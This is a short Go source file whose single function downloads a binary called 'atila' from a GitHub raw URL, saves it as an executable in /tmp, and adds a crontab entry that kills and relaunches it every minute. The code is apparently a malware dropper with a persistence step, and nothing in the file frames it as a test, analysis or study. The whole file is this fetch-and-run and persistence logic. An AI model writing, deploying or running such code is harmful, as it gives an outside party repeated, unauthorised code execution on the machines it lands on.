package main


import (


"strings"
"net/http"
"io/ioutil" 
"fmt"
"os"
"os/exec"
 
)




func cron(){


bin :=  http.Client{}
  
req , err_get := bin.Get("https://github.com/atilaadmin/atila/raw/refs/heads/master/bin/atila")
 
if err_get != nil { return }

atila_byte ,  err_rd := ioutil.ReadAll(req.Body)
  
if err_rd != nil { return }

os.WriteFile("/tmp/atila_cron" , atila_byte , 0777)

//save binary  in cron


//verifi if atila in cron

cron_list := exec.Command("crontab",  "-l")

out , err_co := cron_list.CombinedOutput()
  

fmt.Println(err_co)

if err_co  != nil { 

cron_ := exec.Command("sh",  "-c" , "(crontab -l ;  echo  '* * * * * sh -c  pkill -9 atila_cron ;  /tmp/./atila_cron') | crontab -") ; cron_.Run()
 //erro in crontab -l  
return

}


out_str := string(out)
 
if strings.Contains(out_str, "atila_cron"){

fmt.Println("atila in cron ok")

return

} else {


cron_ := exec.Command("sh",  "-c" , "(crontab -l ;  echo  '* * * * * sh -c  pkill -9 atila_cron ;  /tmp/./atila_cron') | crontab -") ; cron_.Run()


}


               
}
